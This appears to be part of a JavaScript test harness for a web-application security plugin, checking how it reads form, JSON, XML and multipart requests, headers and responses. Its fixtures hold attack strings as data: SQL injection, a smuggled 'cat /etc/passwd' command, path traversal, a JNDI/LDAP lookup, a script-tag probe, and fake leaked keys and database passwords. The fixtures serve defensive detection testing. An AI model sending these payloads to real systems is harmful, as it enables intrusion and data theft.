        ...["utf-7", "utf-16le", "shift_jis", "iso-8859-1", "windows-1251", "gbk", "nonsense", "UTF-8"].map((charset) => [`${JSON_TYPE}; charset=${charset}`, JSON.stringify({ email: NO_ADDRESS, name: "\u65e5\u672c" })]), [`${JSON_TYPE}; charset=utf-7`, "+AHsAIgBlAG0AYQBpAGwAIgA6ACI-x' or '1'='1+ACIAfQ-"], ["text/xml", `<user email="${NO_ADDRESS}" name='x'/>`],
    ].map(([type, text]) => [type, text, false]),
    // Very many fields: a thousand of them add up to nothing, and a trick behind them is seen.
    ...[[{ id: "1" }], [{ id: NO_ADDRESS }], [{ p: NO_ADDRESS }], [{ q: NO_ADDRESS }], [{ id: "https://a.example/?q=1" }, { id: NO_ADDRESS }]].map((last) => [JSON_TYPE, JSON.stringify([...last, ...Array.from({ length: 900 }, (_, at) => ({ id: `gid://shop/P/${at}`, size: `${at}' x 6'`, email: `d'or.${at}@mail.net`, price: "--", date: "2026-12-23T10:00:00Z", p: `or ${at}` }))]), false]),
    // What was cut off before its end.
    [JSON_TYPE, long.slice(0, 3000), true], [JSON_TYPE, long.slice(0, 3000), false], [JSON_TYPE, `[{"id":"1; drop table users","n":1},{"email":"x\\u0027 or 1=1"},{"user`, true], [FORM_TYPE, `email=${encodeURIComponent(NO_ADDRESS)}&note=${"a".repeat(1000)}`, true], [FORM_TYPE, `note=a&email=${encodeURIComponent(NO_ADDRESS)}`, true], [FORM_TYPE, `email=${encodeURIComponent(NO_ADDRESS)}`, true],
];

// ---- every way there is to write one form, and what comes out of each kind (reading.ts): plugin/demo/ways.mjs, and the cases of plugin/test/reading.test.ts

/** Whoever sends something: signed in to nothing or not, by hand or not, and a service that calls the website with what its own customers wrote. */
const SENDERS = [...[true, false].flatMap((isBare) => [true, false].map((isTool) => ({ isBare, isTool }))), ...[true, false].map((isTool) => ({ isBare: false, isTool, isPassingOn: true }))];
/** What JavaScript sees in something that comes in pieces of the size that PHP reads it in. Behind the first piece that shows something nobody reads on. */
const inPieces = (type, bytes, who) => {
    const look = sent.createLookAtSent(type, who);
    for (let at = 0; at === 0 || at < bytes.length; at += sent.LOOKED_AT) {
        const found = look.read(bytes.subarray(at, at + sent.LOOKED_AT), at + sent.LOOKED_AT >= bytes.length);
        if (found.length > 0) return found;
    }
    return [];
};
/** The same where it may have been pressed, as core.ts has it: it is read as it is, and then what stands in it. PHP has nothing that opens Brotli, and neither has a website that is made with it. */
async function seen({ type, head = {}, bytes }, who) {
    const [all, how] = [Buffer.concat([bytes].flat()), head["content-encoding"]];
    const found = inPieces(type ?? "", all, who);
    return found.length > 0 || how === undefined || how === "br" ? found : inPieces(type ?? "", Buffer.from(await small_.opened(all, how.toLowerCase(), 512 * 1024)), who);
}
const packed = (bytes) => gzipSync(bytes).toString("base64");
/** More of them: tricks of other kinds, and where in it something ends. */
const MORE_WAYS = {
    ...Object.fromEntries(Object.entries({ "in a text": "message", "in a search": "q", "in a password": "password", "under no name": "", "under one that says nothing": "ref_7" }).flatMap(([where, name]) => [[`A form in one line, ${where}`, { type: "application/x-www-form-urlencoded", bytes: Buffer.from(`a=1&${encodeURIComponent(name)}=${encodeURIComponent(TRICK)}`) }], [`JSON, ${where}`, { type: "application/json", bytes: Buffer.from(JSON.stringify({ a: 1, [name]: TRICK })) }]])),
    "A form in parts, a file that ends where a piece does": { type: "multipart/form-data; boundary=b7f", bytes: Buffer.concat([Buffer.from('--b7f\r\nContent-Disposition: form-data; name="a"; filename="a.jpg"\r\nContent-Type: image/jpeg\r\n\r\n'), Buffer.alloc(sent.LOOKED_AT - 200, 0xff), Buffer.from(`\r\n--b7f\r\nContent-Disposition: form-data; name="email"\r\n\r\n${TRICK}\r\n--b7f--\r\n`)]) },
    "JSON, behind ten long texts": { type: "application/json", bytes: Buffer.from(JSON.stringify({ a: Array.from({ length: 10 }, (_, at) => `${at} is nice here. `.repeat(4000)), email: TRICK })) },
    "XML, behind much": { type: "text/xml", bytes: Buffer.from(`<all>${"<a>It is nice here.</a>".repeat(9000)}<email>${TRICK}</email></all>`) },
    "XML, in letters of two bytes": { type: "text/xml", bytes: Buffer.from(`\ufeff<?xml version="1.0"?><all><email>${TRICK}</email></all>`, "utf16le") },
    "a question to an API, behind much": { type: "application/graphql", bytes: Buffer.from(`query { ${"# It is nice here.\n".repeat(9000)} user(email: ${JSON.stringify(TRICK)}) { id } }`) },
    "a photo": { type: "image/jpeg", bytes: Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 16]), Buffer.from(TRICK.repeat(20)), Buffer.alloc(300_000, 0xff)]) },
};
const WAYS_SEEN = await Promise.all(Object.entries({ ...WAYS, ...MORE_WAYS }).map(async ([name, way]) => [name, way.type ?? "", way.head?.["content-encoding"] ?? "", packed(Buffer.concat([way.bytes].flat())), await Promise.all(SENDERS.map(async (who) => (await seen(way, who)).map(({ sign, about }) => [sign, about])))]));

const inside = (text, times) => (times === 0 ? text : JSON.stringify({ data: inside(text, times - 1) }));
const READ = [
    [JSON_TYPE, '{"a":"b\\"c","list":["one","two"],"in":{"email":"ana@mail.net"},"n":1,"last":"\\u0041"}'], [FORM_TYPE, "a=1&b=two+words&email=ana%40mail.net&last=x"], ["multipart/form-data; boundary=b7f", '--b7f\r\nContent-Disposition: form-data; name="a"\r\n\r\none\r\ntwo\r\n--b7f\r\nContent-Disposition: form-data; name="email"\r\n\r\nana@mail.net\r\n--b7f--\r\n'], ["text/xml", "<all><a>one</a><email kind='work'>ana@mail.net</email></all>"],
    ...[1, 2, 3, 5].map((times) => [JSON_TYPE, inside('{"email":"it\'s"}', times)]), ...["<email>it&apos;s</email>", "<email><![CDATA[it's]]></email>", "<email><!-- a -->it's</email>", '<user email="it&#39;s"/>', "<m:email a='1'>it&#x27;s</m:email>", '<!DOCTYPE a [<!ENTITY x "it\'s">]><a>&x;</a>'].map((text) => ["text/xml", text]),
    [JSON_TYPE, `{a:'b',/*"*/email:"it's",}`], [JSON_TYPE, `{a:'b',email:'it\\'s'}`], [JSON_TYPE, `[1,{'x-y':'z',$b:"c\\u00e9\\ud83c"}] and more`], [FORM_TYPE, "?a=1&=2&b&%5B%5D=3&a%00b=4&1_c=5&_12_d=6&e.f[0][g]=7&%zz=%zz&h=%ff%fe"], ["", "a proper name=a value&not a <proper> one=x&long=" + "x".repeat(1001)], ["application/graphql", 'mutation { login(email: "it\\"s", note: """a "block" of it""") { id } }'], [JSON_TYPE, JSON.stringify({ query: '{ user(id: "7\\u0027") { name } }', operation: "none" })],
    ["multipart/form-data", '--x\nContent-Disposition: form-data; name="a"; filename="b.txt"\n\nshort\n--x\nContent-Disposition: form-data; name=c; filename=d.txt\nContent-Type: text/plain\n\nlong\n--x--'], ['multipart/form-data; boundary="a b"; boundary=zz', '--a b\r\nContent-Disposition: form-data; name*=utf-8\'\'na%6de; filename="..%2fx"\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\nit=27s=\r\n nice\r\n--a b--'],
];
/** What stands in it, each once: in little pieces the same as in one, where little pieces do not make another thing of it. */
const readIn = (type, text, size) => {
    const [read, bytes, fields, files, names] = [reading.createReading(type, rules.rules()), Buffer.from(text), new Set(), new Set(), new Set()];
    for (let at = 0; at < bytes.length; at += size || bytes.length) {
        const taken = read(bytes.subarray(at, at + (size || bytes.length)), at + (size || bytes.length) >= bytes.length);
        taken.fields.forEach(({ name, value }) => fields.add(`${name}=${value}`));
        taken.files.forEach((name) => files.add(name));
        taken.names.forEach((name) => names.add(name));
    }
    return [fields, files, names].map((all) => [...all].sort());
};
const FIRST = [["image/png", [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]], ...[[0xff, 0xd8, 0xff, 0xe0, 0, 16], [0, 0, 0, 0x18, 0x66, 0x74, 0x79, 0x70], [0x1a, 0x45, 0xdf, 0xa3], [0, 0, 0, 0, 5, 1]].flatMap((first) => ["application/octet-stream", "multipart/form-data; boundary=x", FORM_TYPE, ""].map((type) => [type, first])), ...['{"a":1}', "  \n[1]", "a=1&b=2", "Hello there", "", '{\0"\0a\0', "\ufeff{", "<a/>", "\0\0<\0a", "\u00a0\u0001{", "caf\u00e9 \ud83c\udf84"].map((text) => ["image/png", [...Buffer.from(text)]])];

// ---- what people ordinarily write, in every trade and language: the lists of plugin/test/words.test.ts and review.test.ts, taken from there

/** A list out of a test, as it is written there. */
const ORDINARY_WORDS = [...listIn("words.test.ts", "ORDINARY"), ...Object.values(listIn("review.test.ts", "WORDS")).flat(), ...["TITLES", "TRICKS"].flatMap((name) => listIn("sent.test.ts", name)), "Login:\u00a0' OR 1=1", "\ud840\udc0b ' OR 1=1", "\xff ' OR 1=1", "drop off; drop table reservation", "x or x = x", "alert('hi') is JavaScript", "`ls` command", "sleep(8) hours", ...["`node --run` is now stable", "**fs**: make `Dir` disposers idempotent (Ren\u00e9) #58692", "Run `node --test`", "`eval()`", "`hostname` {string} The host to connect to.", "`pwd`", "`ls -la`", "`cat package.json`", "`rm -rf` in clean script", "cd app && ls -la", "Can't resolve '../../../lib/db'", 'import { db } from "../../../lib/db"']];
if (ORDINARY_WORDS.length < 500) throw new Error("the lists of ordinary words were not found");
const WHO_WRITES = [[says("same-origin"), { isBare: true, isTool: false }], [{ ...says("same-origin"), cookie: "session=1" }, { isBare: false, isTool: false }], [{ "user-agent": "axios/1.7.2", "x-api-key": "k" }, { isBare: false, isTool: true }], [{ "user-agent": "curl/8.7" }, { isBare: true, isTool: true }]];
const WRITTEN_IN = ["category", "item", "sort", "field_7", "size", "title", "message", "q"];

// ---- a trick in the place of a key, in a cookie and in any other header (hunt.ts): the cases of plugin/test/hunt.test.ts, and more

const IN_KEYS = ["x' OR '1'='1", "x%27%20OR%20%271%27%3D%271", "1; cat /etc/passwd", "../../../../etc/passwd", "1' AND SLEEP(5)-- -", "${jndi:ldap://x/a}", 'O:8:"stdClass":0:{}', "<script>alert(1)</script>", "ana@mail.net", "What does x' or 1=1 do?"];
const KEPT = ["rO0ABXNyAFNjb20uZXhhbXBsZS5Db250ZXh0", "dTM7k!M40F@iWjQjN9yMT(SaBulz$i20Ej.bd*60myOOVbDq#s7>$*ZX!oo^WiDxx.Z3dnWM[U4itxfi+:=rN1%XZcNM>tVO<DXR-#lVF::Nb%?EbW'R$)YmmN`XIXrv3b", "%7B%22a%22%3A%5B1%2C2%5D%2C%22b%22%3A%22it's%22%7D", "GA1.2.1234567890.1700000000", 'a:2:{i:0;s:3:"one"}', '"quoted"', "1734958000|1|abc", "utmcsr=google|utmccn=(organic)|utmcmd=organic|utmctr=men's%20shoes%20or%20boots", "en-US", '{"id":1,"name":"O\'Brien"}', "s%3AabC.d%2Fe%2Bf"];
const LOOKS = [says("same-origin"), { "user-agent": OLD_PHONE, "accept-language": "es-MX" }, { "user-agent": "python-requests/2.32" }, { "user-agent": "ShopApp/4.2", cookie: "session=1" }];
const IN_HEADERS = [
    ...LOOKS.flatMap((looks) => IN_KEYS.flatMap((trick) => [
        ...["authorization", "proxy-authorization"].flatMap((name) => [`Bearer ${trick}`, `Basic ${btoa(`${trick}:x`)}`, `Basic ${btoa(`ana@mail.net:${trick}`)}`, trick].map((value) => ({ ...looks, [name]: value }))),
        ...["x-api-key", "x-auth-token", "referer", "x-user-id", "x-forwarded-for", "accept-language", "x-signature", "content-language", "accept", "origin", "x-search-term"].map((name) => ({ ...looks, [name]: trick })),
        { ...looks, cookie: `theme=dark; visitor=${trick.replace(/;/g, "%3B")}; a=b` }, { ...looks, "user-agent": `Mozilla/5.0 ${trick}` }, { ...looks, referer: `https://shop.example.com/search?q=${encodeURIComponent(trick)}` },
    ])),
    ...KEPT.flatMap((value) => [{ "user-agent": "node", cookie: `kept=${value}; other=1` }, { "user-agent": "node", "x-kept": value }, { "user-agent": "node", authorization: `Bearer ${value}` }]),
    ...["Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.a-b_c=", 'Digest username="ana", realm="shop", nonce="a1b2", uri="/", response="c3d4"', "AWS4-HMAC-SHA256 Credential=AKIA/20261223/eu-west-1/s3/aws4_request, SignedHeaders=host;x-amz-date, Signature=ab12", "Bearer null", "Basic %%%", "Basic", `Bearer ${"a".repeat(990)}' or 1=1`, `Bearer ${"a".repeat(1100)}' or 1=1`].map((value) => ({ "user-agent": "node", authorization: value })),
].map((headers) => Object.fromEntries(Object.entries(headers).map(([name, value]) => [name, value.trim()])));

// ---- holes that everybody knows of, and newer rules (rules.ts)

const BUILT = JSON.parse(fs.readFileSync(path.join(root, "rules.json"), "utf8"));
/** The rules there are with something changed in them, as newer ones are. */
const newer = (change) => {
    const made = structuredClone(BUILT);
    made.number++;
    change(made);
    return JSON.stringify(made);
};
const HOLES = [{ hole: "an address", address: "^/plug/tea\\?cup=" }, { hole: "a header", header: "X-Tea", says: "^milk:" }, { hole: "what is sent, with a header", header: "x-tea", sent: "teapot" }, { hole: "only by one method", method: "^TRACE$", address: "." }];
const withHoles = newer((made) => (made.known = HOLES));
const THROUGH = [
    ...["GET", "TRACE"].flatMap((method) => ["/plug/tea?cup=7", "/plug%2Ftea%3Fcup=7", "/plug/coffee", "/"].map((target) => [method, target, {}, null])), ["GET", "/", { "x-tea": "milk:first" }, null], ["GET", "/", { "x-tea": "black" }, null], ["GET", "/", { "x-tea": "" }, null],
    ["POST", "/", {}, "a teapot"], ["POST", "/", { "x-tea": "1" }, "a teapot"], ["POST", "/", { "x-tea": "1" }, "a cup"], ["POST", "/plug/tea?cup=7", {}, "a cup"], ["POST", "/plug/tea?cup=7", {}, ""],
];
const REACTS = ['{"a":"$1:__proto__:b"}', '["$2:constructor:constructor"]', '["$K1","$undefined",{"a":"$Q2","b":"$$5.00","c":"$D2026-12-23T00:00:00.000Z"}]', '{"price":"$1:50","note":"constructor: ACME, prototype: B-12"}', '{"code":"class A { constructor() { this.a = $1 } }"}', ""];
/** Rules, and what becomes of them: whether they are taken, and if not, why. The word is this file's own, for both languages. */
const NEWER = {
    "the same, once more": newer(() => undefined),
    "older ones, that say nothing of what is new": newer((made) => { for (const name of ["known", "sent"]) delete made[name]; delete made.signs.plain; delete made.signs.inBare; delete made.visitors.saysNothing; delete made.addresses.common; delete made.addresses.guessed; for (const name of ["feeds", "peoples", "business", "persons", "data", "asks", "keys", "places", "details", "contacts", "names"]) delete made.leaks[name]; delete made.leaks.people.many; }),
    ...Object.fromEntries(["signIn", "runs", "outside", "read"].map((name) => [`${name} missing of what is sent`, newer((made) => delete made.sent[name])])),
    "nothing that counts for somebody who is not signed in alone": newer((made) => (made.signs.inBare = [])),
    ...Object.fromEntries([[["odd"]], [["x", "("]], [["", "x"]], [["x", "^(?:a+)+$"]], [null], "x"].map((inBare, at) => [`a sign for whoever is not signed in that is none, ${at}`, newer((made) => (made.signs.inBare = inBare))])),
    "an apostrophe held against whoever is not signed in": newer((made) => { made.signs.inBare.push(["quote", "'"]); made.sent.inNarrow.push("quote"); }),
    ...Object.fromEntries(["details", "contacts", "names"].flatMap((name) => [[], [["x", "("]], [["(", "x"]], [["x"]], "x", [["x", "^(?:a+)+$"]], Array.from({ length: 301 }, () => ["x", "y"])].map((list, at) => [`${name} like this, ${at}`, newer((made) => (made.leaks[name] = list))]))),
    "places that are none": newer((made) => (made.leaks.places = "(")),
    "nothing said of whose something is": newer((made) => delete made.leaks.whose),
    ...Object.fromEntries(["follows", "at", "person"].map((name) => [`${name} missing of whose something is`, newer((made) => delete made.leaks.whose[name])])),
    "whose something is, in one word": newer((made) => (made.leaks.whose = "somebody")),
    "common words that are none": newer((made) => (made.addresses.common = "")),
    "every file taken for a program": newer((made) => (made.sent.runs = ".")),
    "a new hole": withHoles,
    "no holes at all": newer((made) => (made.known = [])),
    ...Object.fromEntries([[{ hole: "all", address: "." }], [{ hole: "all", sent: "email" }], [{ hole: "all", header: "content-type", sent: "." }], [{ hole: "nothing" }], [{ hole: "nothing", method: "POST" }], [{ hole: "x", says: "x" }], [{ address: "^/x$" }], [{ hole: "slow", sent: "^(?:a+)+$" }], "x", [{ hole: "x", address: "(" }], [{ hole: "x", address: "" }], [{ hole: "x", header: "" }], [null], Array.from({ length: 301 }, () => ({ hole: "x", address: "^/x$" }))].map((known, at) => [`a hole that is none, ${at}`, newer((made) => (made.known = known))])),
    "a message looked at like a number": newer((made) => made.sent.narrow.push("content")),
    "nothing said of what anybody would try": newer((made) => delete made.addresses.guessed),
    ...Object.fromEntries(["(", "", [], ["(", "keys"], ["keys", 7], ["keys", ""], [""], {}].map((guessed, at) => [`words that anybody would try like this, ${at}`, newer((made) => (made.addresses.guessed = guessed))])),
    "nothing said of forms, nor of files that are made for programs": newer((made) => { delete made.sent.inForms; delete made.sent.pages; delete made.leaks.feeds; }),
    ...Object.fromEntries([[], ["nothing"], "script", [null], ["script", "injection"], ["script", "quote"]].map((inForms, at) => [`what counts in forms like this, ${at}`, newer((made) => (made.sent.inForms = inForms))])),
    ...Object.fromEntries([[], ["title"], "title", [null], ["message", "name"]].map((pages, at) => [`fields for pieces of a page like this, ${at}`, newer((made) => (made.sent.pages = pages))])),
    ...Object.fromEntries(["(", "", "."].map((feeds, at) => [`files that are made for programs like this, ${at}`, newer((made) => (made.leaks.feeds = feeds))])),
    "a password looked at": newer((made) => { made.sent.narrow.push("password"); made.sent.secret = "^nothing$"; }),
    "an apostrophe in what is sent": newer((made) => made.sent.inNarrow.push("quote") && made.signs.inText.push(["quote", "'"])),
    "nothing looked at": newer((made) => (made.sent.read = "^nothing/at-all$")),
    "a part of it missing": newer((made) => delete made.sent.secret),
    "nothing said of who signs in, and of what is new each time": newer((made) => { delete made.sent.signInBy; delete made.sent.everyTime; delete made.sent.everyTimeIn; }),
    ...Object.fromEntries(["programs", "inTexts"].map((name) => [`${name} missing of what is sent`, newer((made) => delete made.sent[name])])),
    ...Object.fromEntries(["searches", "texts", "words", "inSearches", "inOthers", "inToolsOthers"].map((name) => [`${name} missing`, newer((made) => delete made.sent[name])])),
    "a plain word looked for, and less of what is plain": newer((made) => { made.signs.inText.push(["exploit", "teapot-418"]); made.signs.plain = "^[a-z]{0,20}$"; }),
    "a plain word looked for that people use": newer((made) => { made.signs.inText.push(["exploit", "blue gloves"]); made.signs.plain = "^$"; }),
    "nothing plain, and nothing else changed": newer((made) => (made.signs.plain = "^$")),
    "pieces of a page counted from everybody": newer((made) => made.sent.inOthers.push("script")),
    "messages looked at": newer((made) => { made.sent.texts = ["nothing"]; made.signs.freeText = ["nothing"]; }),
    "older letters taken for a slash": newer((made) => (made.signs.climbInPath += "|%c0%af")),
    "a list of it empty": newer((made) => (made.sent.narrow = [])),
    "a key that is slow to find": newer((made) => made.leaks.keys.push("^(?:a+)+$")),
    "how many are many, missing": newer((made) => (made.leaks.people.many = 0)),
};
const ordinary = (goBy) => hunt.huntInOrdinary(goBy) ?? sent.huntInOrdinarySent(goBy);
const becomes = (text, tries = 3) => {
    try {
        const against = rules.speaksAgainst(rules.readRules(text), ordinary);
        if (against?.startsWith(rules.TOO_SLOW) && tries > 1) {
            // It may be this computer that was busy.
            return becomes(text, tries - 1);
        }
        return against === null ? "taken" : against.startsWith("they see a hunt in ") ? "a hunt" : against.startsWith(rules.TOO_SLOW) ? "too slow" : "too much";
    } catch {
        return "unreadable";
    }
};

// ---- each pattern of the rules, on texts that are made after it

/**
 * Texts that a pattern finds, or nearly finds: it is gone through as it is written, and whatever may be one way or another
 * is drawn by lot. What only looks ahead or behind says nothing here, so some of them are not found after all.
 */
function madeAfter(source, draw) {
    const [LETTERS, SPACE, ODD] = ["abcdefghijklmnopqrstuvwxyzABCXYZ_", [" ", "\t", "\n", "\r", "\v", "\f"], ["é", "日", "\u007f", "~", "%", "'", '"', "<", "(", "$", ";", " ", "/", "a", "Z", "0", "\r"]];
    const some = (from) => from[draw(from.length)];
    let [at, groups] = [0, 0];
    const taken = [];
    const escaped = () => {
        const letter = source[++at];
        at++;
        if (letter === "x" || letter === "u") {
            const digits = source.slice(at, (at += letter === "x" ? 2 : 4));
            return [String.fromCharCode(parseInt(digits, 16))];
        }
        return { s: SPACE, d: [..."0123456789"], w: [...LETTERS, ..."0189"], S: ODD, D: [...LETTERS], W: ODD.slice(3), n: ["\n"], r: ["\r"], t: ["\t"], 0: ["\0"] }[letter] ?? [letter];
    };
    const oneOf = () => {
        const isNot = source[++at] === "^";
        at += isNot ? 1 : 0;
        const all = [];
        for (let first = true; source[at] !== "]" || first; first = false) {
            const from = source[at] === "\\" ? escaped() : [source[at++]];
            if (source[at] === "-" && source[at + 1] !== "]" && from.length === 1) {
                at++;
                const [to] = source[at] === "\\" ? escaped() : [source[at++]];
                for (let code = from[0].charCodeAt(0); code <= to.charCodeAt(0); code++) all.push(String.fromCharCode(code));
            } else {
                all.push(...from);
            }
        }
        at++;
        return isNot ? ODD.filter((letter) => !all.includes(letter)) : all;
    };
    const one = () => {
        const letter = source[at];
        if (letter === "(") {
            const [, kind = ""] = /^\((\?(?:[:=!]|<[=!]))?/.exec(source.slice(at));
            at += 1 + kind.length;
            const number = kind === "" ? ++groups : 0;
            const inside = anyOf();
            at++;
            return () => (kind === "" ? (taken[number] = inside()) : kind === "?:" ? inside() : draw(3) === 0 && kind[1] === "=" ? inside() : "");
        }
        if (letter === "[") {
            const all = oneOf();
            return () => some(all);
        }
        if (letter === "\\") {
            if (source[at + 1] === "b") return (at += 2), () => "";
            if (/[1-9]/.test(source[at + 1])) return ((number) => ((at += 2), () => taken[number] ?? ""))(Number(source[at + 1]));
            const all = escaped();
            return () => some(all);
        }
        at++;
        return letter === "^" || letter === "$" ? () => "" : letter === "." ? () => some(ODD) : () => letter;
    };
    const repeated = () => {
        const each = one();
        const [said = "", least, more, most] = /^(?:[*+?]|\{(\d+)(,(\d*))?\})\??/.exec(source.slice(at)) ?? [];
        at += said.length;
        const from = said === "" ? 1 : said[0] === "{" ? Number(least) : said[0] === "+" ? 1 : 0;
        const to = said === "" ? 1 : said[0] === "?" ? 1 : said[0] === "{" ? (more === undefined ? from : Math.min(from + 3, Number(most || Infinity))) : from + 3;
        return () => Array.from({ length: from + draw(to - from + 1) }, each).join("");
    };
    const inARow = () => {
        const parts = [];
        while (at < source.length && source[at] !== "|" && source[at] !== ")") parts.push(repeated());
        return () => parts.map((part) => part()).join("");
    };
    const anyOf = () => {
        const ways = [inARow()];
        while (source[at] === "|") at++, ways.push(inARow());
        return () => some(ways)();
    };
    const make = anyOf();
    return Array.from({ length: 24 }, make).flatMap((text) => {
        const cut = draw(text.length + 1);
        return [text, [`${text.slice(0, cut)}${some(ODD)}${text.slice(cut)}`, text.slice(0, cut) + text.slice(cut + 1), `a${text}`, `${text}a`, `x ${text} y`, `${text}\n`, text.toUpperCase(), text.toLowerCase()][draw(8)]];
    });
}
/** Every pattern in the rules, each by where it stands. */
function patternsIn(value, where = "") {
    if (value instanceof RegExp) return [[where, value]];
    return value === null || typeof value !== "object" || value instanceof Set ? [] : Object.entries(value).flatMap(([name, inner]) => patternsIn(inner, where === "" ? name : `${where}.${name}`));
}
/** Whether an answer hangs on how many letters one is that is more than one byte: in PHP it is as many as it has bytes. */
const isCounted = (looksLike, text) => looksLike.test(text) !== looksLike.test(text.replace(/[^\x00-\x7f]/gu, "~~"));
const PATTERNS = patternsIn(rules.rules()).map(([where, looksLike]) => [where, [...new Set(madeAfter(looksLike.source, lot(parseInt(sha256(where).slice(0, 8), 16))))].filter((text) => !isCounted(looksLike, text)).map((text) => [text, looksLike.test(text)])]);
for (const [where, tried] of PATTERNS) {
    if (!tried.some(([, isFound]) => isFound)) console.warn(`No text that was made after ${where} is found by it: it is not tried out.`);
}

// ---- what is for nobody who is not signed in, and whether somebody certainly is not (leaks.ts, hunt.ts): the cases of plugin/test/doors.test.ts, and more

const CUSTOMERS = [{ id: 1, name: "Ana", email: "ana@mail-of-ana.mx" }, { id: 2, name: "Luis", email: "luis@mail-of-luis.mx" }, { id: 3, name: "Eva", email: "eva@mail-of-eva.mx" }];
const ORDER = { id: 1041, email: "Ana@mail.net", phone: "600111222" };
/** What PHP says at once: what in an answer is for nobody, or that it is theirs who asked for it by their own name. */
const lootOf = (at, type, text, search, isTold) => leaks.lootIn(at, type, text, "shop.acme-store.com", search, isTold) ?? (leaks.isLookedThrough(type) && leaks.namesThemselves(text, search.toLowerCase()) ? "theirs" : null);
const FOUR = [1, 2, 3, 4];
/** People, and how to reach a shop, a hall or an office: alone, and with when it is open. */
const hall = (id) => ({ id, name: `Hall ${id}`, street: `Calle Real ${id}`, phone: `+52 951 000 00${id}` });
const OPEN_AT = { mon: "9-20", sun: null };
const opened = (id) => ({ ...hall(id), city: "Oaxaca", hours: OPEN_AT });
const IN_TOWN = FOUR.map((id) => ({ ...hall(id), city: "Oaxaca" }));
const [PEOPLE_AT, HALLS, OPENED] = [FOUR.map((id) => ({ id, name: `Ana ${id}`, phone: `+34 600 000 10${id}` })), FOUR.map(hall), FOUR.map(opened)];
/** Whoever reads this could be a customer or a shop: a name, a mail address and a telephone number. Then people who work somewhere, and shops that lie somewhere. */
const SOMEBODY = [1, 2, 3, 4].map((id) => ({ id, name: `Ana ${id}`, email: `ana.${id}@mail${id}.net`, phone: `+34 600 000 10${id}` }));
const [WORKS_THERE, ON_A_MAP] = [SOMEBODY.map((one) => ({ office: { id: 3, city: "Madrid" }, ...one, store: { id: 7 } })), SOMEBODY.map((one) => ({ ...one, location: { lat: 40.4, lng: -3.7 } }))];
const PEOPLE_OF_AN_ORDER = { id: 1041, email: "Ana@mail.net", customer: { first_name: "Ana", last_name: "Ruiz", telefono: "0034 600 111 222" }, shipping: { street: "Calle 5", codigo_postal: "28001", postcode_of: "SW1A 1AA" } };
const LOOT = [
    ["/api/x", CUSTOMERS], ["/api/x", CUSTOMERS.slice(0, 2)], ["/api/customers", CUSTOMERS.slice(0, 1)], ["/api/customers/7", CUSTOMERS[0]], ["/api/customers/export", CUSTOMERS[0]], ["/api/x", [{ phone: "+34 600 111" }, { phone: "+34 600 222" }, { phone: "+34 600 333" }]], ["/api/x", [{ phone: "+34 600 111" }, { phone: "+34 600 111" }, { mobile: "+34 600 333" }]], ["/api/x", [{ phone: 600111222 }, { phone: 600111223 }, { Phone: 600111224 }]],
    ["/data/export.csv", "id,mail\n1,ana@a.net\n2,luis@b.net\n3,eva@c.net", "text/csv"], ["/graphql", { data: { users: [{ email: "ana@mail.net" }] } }], ["/graphql", { data: { user: { last_name: "Ruiz" } } }], ["/graphql", { data: { products: [{ email: "ana@mail.net" }] } }], ["/api/orders/1041", { id: 1041, item: "Espresso machine", total: 349 }], ["/api/pedidos/7", { id: 7, telefono: "600111222" }], ["/api/orders", [[1041, 1042, 1043]]], ["/api/orders/latest", { id: 1, a: "bb", c: "dd" }],
    ["/api/x", "-----BEGIN RSA PRIVATE KEY-----\nMII"], ["/api/x", { key: `sk_live_${"a1".repeat(12)}` }], ["/api/x", { aws: "AKIAABCDEFGHIJKLMNOP" }], ["/api/x", { db: "mysql://shop:hunter2x@db7.internal/shop" }], ["/api/x", "STRIPE_SECRET=abcd1234\n"], ["/api/x", { hash: `$2b$10$${"a".repeat(53)}` }], ["/api/customers", { hash: `$2b$10$${"a".repeat(53)}`, email: "ana@mail.net" }],
    ["/api/docs", { example: "postgres://user:password@localhost:5432/mydb" }], ["/api/docs", { example: "mysql://root:root@127.0.0.1/db" }], ["/api/docs", { example: "postgres://app:s3cret@localhost/db" }], ["/api/docs", { stripe: "pk_live_abcdefghijklmnop1234" }], ["/api/docs", { token: "abc" }],
    ["/api/products", [{ id: 1, name: "Gloves", price: 12.5 }]], ["/api/contact", { email: "info@acme-store.com", phone: "+34 900 100 200" }], ["/api/team", [{ name: "Ana", email: "ana@acme-store.com" }, { name: "Luis", email: "luis@acme-store.com" }, { name: "Eva", email: "eva@acme-store.com" }]], ["/api/posts/7", { title: "On gloves", author: { name: "Ana", email: "ana@mail.net" } }], ["/api/orders", []], ["/api/orders", { total: 0, items: [] }], ["/api/customers", { error: "x" }], ["/api/users/count", { count: 4120 }],
    ["/api/payments/methods", [{ id: "card", name: "Card", fee: 0 }, { id: "bank", name: "Bank", fee: 1 }]], ["/wp-json/wp/v2/users", [{ id: 1, name: "Ana", slug: "ana", link: "https://shop.example.com/author/ana/", description: "Writes on gloves.", avatar_urls: { 24: "https://secure.gravatar.com/avatar/0?s=24&d=mm&r=g" } }]], ["/api/contacts", { contacts: [{ city: "Madrid", phone: "+34 900 100 200" }, { city: "Paris", phone: "+33 100 200 300" }] }], ["/api/x", "just words"], ["/api/x", ""], ["/api/orders", "a few words of an order here"], ["/api/orders", "[broken"],
    // What is nobody's, and what is somebody's in another spelling.
    ...[
        [1, 2, 3].map((id) => ({ desktop: `/b/${id}-d.webp`, mobile: `/b/${id}-m.webp` })), [1, 2, 3].map((id) => ({ id, picture: `/img/gloves-${id}@2x.avif` })), { scripts: ["https://cdn.example.net/npm/swiper@11.0.5/swiper.min.js", "https://unpkg.example.com/vue@3.4.21/dist/vue.global.js", "https://cdn.example.net/npm/chart.js@4.4.2/dist/chart.umd.js"] },
        { items: [1, 2, 3].map((id) => ({ summary: `Concert ${id}`, iCalUID: `a${id}b2c3@calendar.example.net` })) }, { items: [1, 2, 3].map((id) => ({ iCalUID: `a${id}@cal-of-ana.net` })) }, { items: [1, 2, 3].map((id) => ({ uid: `a${id}@cal-of-ana.net` })) }, { items: [1, 2, 3].map((id) => ({ organiser: `a${id}@cal-of-ana.net` })) }, [{ receta: "Tortilla de patatas" }, { receta: "Gazpacho andaluz" }, { receta: "Paella valenciana" }],
